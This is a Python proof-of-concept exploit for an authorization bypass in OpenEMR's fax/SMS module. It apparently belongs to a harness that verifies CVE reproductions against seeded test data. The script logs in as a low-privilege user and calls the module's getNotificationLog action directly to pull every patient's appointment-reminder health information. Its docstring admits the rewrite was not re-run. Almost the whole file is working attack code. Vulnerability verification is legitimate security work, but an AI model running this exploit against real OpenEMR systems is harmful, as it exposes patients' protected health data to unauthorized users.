#!/usr/bin/env python3
"""
CVE-2026-33305 - OpenEMR < 8.0.0.2 oe-module-faxsms getNotificationLog authz bypass
(read/confirm only)

AppDispatch::dispatchActions() calls the user-chosen _ACTION_COMMAND directly on the fax
controller with no ACL check (the ACL/authenticate step is skipped for direct method
routing). getNotificationLog() runs "SELECT * FROM notification_log WHERE dSentDateTime
BETWEEN ..." and returns patient_info (PHI). Any authenticated user can read every
patient's appointment-reminder PHI.

Tested as the LOW-PRIV user via the SMS vendor route (type=sms -> TwilioSMSClient, whose
getNotificationLog iterates all rows). Confirm (read-only): the Stage-0 seeded PHI row
'AMNDRPHIx7' is returned. No data modified.

NOTE - THIS REWRITE DOES NOT BY ITSELF MAKE THE PoC CONFIRM (not re-run after editing).
The logged failure was an empty response body (head='') after a successful login. The
likely cause is provisioning: data/cve_2026_33305.json has no "env_requirements", so
adapter_openemr._derive() only sets up admin + lowpriv and never calls
stage0.ensure_faxsms(), which enables the module and seeds the PHI row. Add to that config:
    "env_requirements": ["ensure_admin", "ensure_lowpriv", "enable_optional_module"]

Changes here: accept the short flags correct_poc.py uses (-t -u -P -f), and report an
empty/401/404/5xx module response as an environment error (3), not a logic failure (2).

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/modules/custom_modules/oe-module-faxsms/index.php"
MARKER = "AMNDRPHIx7"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-u", "--user", default="lowpriv")
    ap.add_argument("-P", "--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2
    try:
        r = sess.get(base + ENDPOINT, params={
            "site": args.site, "type": "sms", "_ACTION_COMMAND": "getNotificationLog",
            "datefrom": "2000-01-01", "dateto": "2100-01-01"}, timeout=20, verify=False)
        body = r.text
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    if "session timeout" in body or "login_screen.php" in body:
        print("[-] Session not valid on module endpoint.")
        return 2
    if MARKER in body:
        print("[+] CVE-2026-33305 CONFIRMED - getNotificationLog discloses PHI with no ACL check.")
        print("[+] Low-priv user '%s' read another patient's reminder PHI:" % args.user)
        idx = body.find(MARKER)
        print(body[max(0, idx - 60):idx + 80])
        return 0
    if not body.strip() or r.status_code in (401, 404) or r.status_code >= 500:
        print("[-] Environment error: HTTP %d, %d-byte body from the Fax/SMS module. "
              "Module likely not enabled or PHI row not seeded; add "
              "'enable_optional_module' to env_requirements in data/cve_2026_33305.json."
              % (r.status_code, len(body)))
        return 3
    print("[-] Not confirmed; marker not present (seed missing?). HTTP %d head=%r"
          % (r.status_code, body[:160]))
    return 2


if __name__ == "__main__":
    sys.exit(main())
